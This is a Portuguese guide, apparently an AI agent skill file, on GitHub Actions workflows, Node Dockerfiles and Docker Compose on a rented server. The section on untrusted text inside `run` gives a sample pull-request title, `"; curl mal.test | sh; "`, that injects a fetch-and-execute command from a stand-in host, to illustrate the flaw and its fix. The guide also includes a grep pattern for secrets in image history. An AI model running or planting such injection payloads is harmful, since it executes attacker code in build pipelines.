---
name: guia-infra-ci-conteiner
description: Workflow do GitHub Actions, Dockerfile, Compose e servidor alugado, com modelo pronto, armadilhas e prova. Carregue antes de criar ou mudar CI, imagem ou servidor próprio.
---
# CI e contêiner

Cobre o que compila, testa e empacota. Não cobre onde publicar nem a volta, que são do `guia-infra`, nem a varredura de
vulnerabilidade, que é do `guia-seguranca-varredura`.

## Qual caminho

| Situação | Faça |
|---|---|
| projeto no GitHub, sem CI | um workflow só, com tipos, lint, teste e build, em toda proposta de mudança |
| a plataforma publica sozinha a cada push | o CI só confere; não crie um segundo caminho de publicação |
| a plataforma aceita o projeto sem Dockerfile | não crie um: é mais uma coisa para atualizar |
| precisa de programa do sistema, ou vai para servidor próprio | Dockerfile em estágios |
| só quer o banco nesta máquina | Compose com o banco, e o app fora dele |
| CI lento | veja qual passo demora antes de mexer; quase sempre é instalação sem cache ou teste em fila |

## Receitas

**Workflow de conferência**
```yaml
name: conferir
on:
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read
concurrency:
  group: conferir-${{ github.ref }}
  cancel-in-progress: true
jobs:
  conferir:
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version-file: .nvmrc
          cache: npm
      - run: npm ci
      - run: npm run typecheck
      - run: npm run lint
      - run: npm test
      - run: npm run build
```
- Rode só os scripts que o `package.json` tem. Cada comando passa nesta máquina antes de ir para o arquivo.
- Sem `.nvmrc` no projeto, troque `node-version-file` por `node-version:` com a versão que ele usa.
- Confira o código de cada versão no dia, na página de etiquetas do repositório, com `web_ler`. A pessoa também pode
  rodar `gh api repos/actions/checkout/commits/v7.0.1 -q .sha`, ou deixar a etiqueta e gerar a trava com `gh actions-lock`, que grava `.github/workflows/actions.lock`; ela não cobre
  workflow reutilizável de fora, que vai pelo SHA, nem GitHub Enterprise Server.
- Alguém precisa atualizar o que ficou preso: `.github/dependabot.yml` com `github-actions`, `npm` e `docker`, semanal.
- Teste que precisa de Postgres: bloco `services`, com a mesma versão de produção.

**Texto de fora dentro de `run`.** Título, branch e comentário são escritos por qualquer pessoa, e a expressão é colada
no comando antes de rodar.
```yaml
# fraco: o título `"; curl mal.test | sh; "` roda como comando
- run: echo "${{ github.event.pull_request.title }}"
# bom
- env:
    TITULO: ${{ github.event.pull_request.title }}
  run: echo "$TITULO"
```

**Workflow que publica.** Fica em arquivo separado do que confere.
- `concurrency` com `cancel-in-progress: false`: publicação cortada no meio é pior que esperar.
- Segredo só no job que publica, dentro de um `environment`. Melhor ainda, sem segredo: a nuvem confia no GitHub por
  OIDC (`id-token: write`), presa ao repositório e à branch. Em repositório criado depois de 15/07/2026, o campo `sub`
  traz números junto do nome, e a política no formato antigo falha.
- Aprovação manual por `environment` não existe em repositório privado nos planos Free, Pro e Team. Não prometa: use
  disparo manual, `workflow_dispatch`.
- `pull_request_target` roda com segredo e não pode executar código da proposta. Em repositório público do github.com
  ele já vem bloqueado; no privado, não conte com isso.

**Dockerfile de servidor Node**
```dockerfile
# syntax=docker/dockerfile:1
FROM node:26-slim AS build
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci
COPY . .
RUN npm run build && npm prune --omit=dev

FROM node:26-slim
ENV NODE_ENV=production
WORKDIR /app
COPY --from=build /app/package.json ./
COPY --from=build /app/node_modules ./node_modules
COPY --from=build /app/dist ./dist
USER node
EXPOSE 3000
CMD ["node", "dist/server.js"]
```
- Use a versão do Node do projeto. Em produção, prenda a imagem pelo resumo: `node:26-slim@sha256:...`, com o valor que
  `docker buildx imagetools inspect node:26-slim` mostrar hoje.
- `.dockerignore`: `.git`, `node_modules`, `.env*`, `dist`, `.scratch`. Sem ele, o segredo desta máquina entra na
  imagem.
- Segredo de compilação: `RUN --mount=type=secret,id=npm,env=NPM_TOKEN npm ci`. `ARG` e `ENV` ficam no histórico da
  imagem.
- Next: `output: "standalone"` e copie `.next/standalone`, `.next/static` e `public`.
- Pasta em que o app grava precisa ser do usuário `node`: `RUN mkdir -p /dados && chown node /dados`, antes do `USER`.
- Biblioteca com parte nativa: compile e rode na mesma família de imagem. Alpine usa outra biblioteca de sistema.

**Encerrar direito.** A plataforma manda `SIGTERM`, espera e mata. O app para de aceitar, termina o que começou e sai.
```ts
process.on("SIGTERM", () => {
  servidor.close(async () => { await banco.end(); process.exit(0); });
  setTimeout(() => process.exit(1), 8_000).unref(); // pedido preso não segura a troca
});
```
`CMD npm start` põe o npm no meio e o sinal pode não chegar: chame o `node` direto. O processo 1 não recolhe filhos: se
o app abre outros programas, rode com `--init`.

**Compose num servidor alugado**
```yaml
services:
  app:
    image: ghcr.io/dono/app:1.4.2
    env_file: .env
    restart: unless-stopped
    init: true
    depends_on: { banco: { condition: service_healthy } }
    healthcheck:
      test: ["CMD", "node", "-e", "fetch('http://127.0.0.1:3000/vivo').then(r=>process.exit(r.ok?0:1),()=>process.exit(1))"]
  banco:
    image: postgres:18
    env_file: .env.banco
    volumes: ["dados:/var/lib/postgresql"]
    restart: unless-stopped
    healthcheck: { test: ["CMD-SHELL", "pg_isready -U postgres"], interval: 5s }
  caddy:
    image: caddy:2-alpine
    ports: ["80:80", "443:443"]
    volumes: ["./Caddyfile:/etc/caddy/Caddyfile:ro", "caddy:/data"]
    restart: unless-stopped
volumes: { dados: {}, caddy: {} }
```
- Só o Caddy abre porta. `Caddyfile` de duas linhas: `loja.exemplo {` com `reverse_proxy app:3000`. Ele cuida do HTTPS;
  perder `/data` faz pedir certificado de novo, e o emissor limita a 5 iguais por semana.
- Porta publicada pelo Docker passa por fora do UFW. Para ver o banco daqui, `127.0.0.1:5432:5432` e um túnel SSH.
- Da imagem 18 em diante, o volume do Postgres é `/var/lib/postgresql`. Nas anteriores, `/var/lib/postgresql/data`. No
  lugar errado, os dados ficam fora do volume e somem ao recriar.
- Trocar a versão maior da imagem do Postgres não converte os dados: precisa de `pg_dump` e `pg_restore`.
- Não monte `docker.sock` num contêiner que atende gente: é entregar o servidor.
- Etiqueta da imagem é a versão, nunca `latest`. É ela que permite voltar.

**Repositório com vários projetos.** Um job por projeto, com `paths`. Job obrigatório que não roda por causa do `paths`
deixa a proposta esperando para sempre: faça um job final que sempre roda e confere os outros.

## Bibliotecas e programas

| Preciso de | Programa | Não use quando | Licença |
|---|---|---|---|
| erro de escrita em workflow | `actionlint` | não há Actions | MIT |
| falha de segurança em workflow | `zizmor` | idem | MIT |
| travar versão de action | `gh actions-lock` (extensão do `gh`) | GitHub Enterprise Server | MIT |
| conselho sobre Dockerfile | `docker build --check .`; `hadolint` se já usam | | GPL-3.0 (hadolint) |
| publicar em servidor alugado sem parar | Kamal | já há plataforma | MIT |

Nenhum deles vem do npm. Se não estiver instalado, peça ou diga que não conferiu: não procure pacote de nome parecido.

## Armadilhas

| Por hábito | O que vale | Como se descobre |
|---|---|---|
| `corepack enable` em `node:26` | não vem mais desde o Node 25: `npm i -g pnpm@<versão do packageManager>` | `corepack: not found` |
| biblioteca nativa que instala e não funciona no npm 12 | ele não roda script de instalação sem aprovação: `npm install-scripts approve <pacote>` | `Could not locate the bindings file` |
| `npm install` no CI | `npm ci`, que respeita a trava | `package-lock.json` muda sozinho |
| `COPY . .` antes de instalar | copie só os dois `package*.json` primeiro | toda mudança reinstala tudo |
| `continue-on-error: true` | conserte; se for só aviso, ponha em job à parte com esse nome | CI verde com teste vermelho |
| repetir teste que falha às vezes | ache a espera errada; repetir esconde defeito de disputa | falha 1 em 10 |
| `cache` no job que publica pacote | sem cache nele: uma proposta pode gravar ali | leia quem mais escreve na chave |
| `restart: always` para app que cai ao subir | leia o registro da primeira queda | contador de reinícios |

## Como conferir
O app recusa `docker` e `gh` no `bash`. Prove aqui a compilação, o início e o encerramento sem contêiner, e deixe este
bloco em `pendente` para a pessoa rodar:
```bash
docker build --check . && docker build -t app:teste .
docker run --rm app:teste id                          # não pode ser uid=0
docker run -d --name t --env-file .env.teste -p 127.0.0.1:3000:3000 app:teste
curl -fsS http://127.0.0.1:3000/saude
time docker stop t && docker inspect -f '{{.State.ExitCode}}' t   # menos de 10 s, saída 0
docker history --no-trunc app:teste | grep -iE "token|secret|senha"   # nada
docker rm t && docker rmi app:teste                   # só o que você criou
```
- Ler o arquivo não prova que a imagem sobe: até alguém rodar, é `nao_conferido`.
- Workflow: rode cada `run` numa cópia limpa, sem `node_modules` nem arquivo ignorado. Pega o que só existe aqui.
  A cópia leva também o que ainda não foi salvo no Git, que um `git clone` deixaria de fora:
```bash
mkdir -p .scratch/limpa && git ls-files -co --exclude-standard -z -- . ':!.scratch' \
  | tar --null --ignore-failed-read -T - -cf - | tar -xf - -C .scratch/limpa
```
- O validador diz que o arquivo está bem escrito. Que ele funciona, só a primeira execução no GitHub diz: até lá, é
  `nao_conferido`.

Conferido em 25/12/2026.
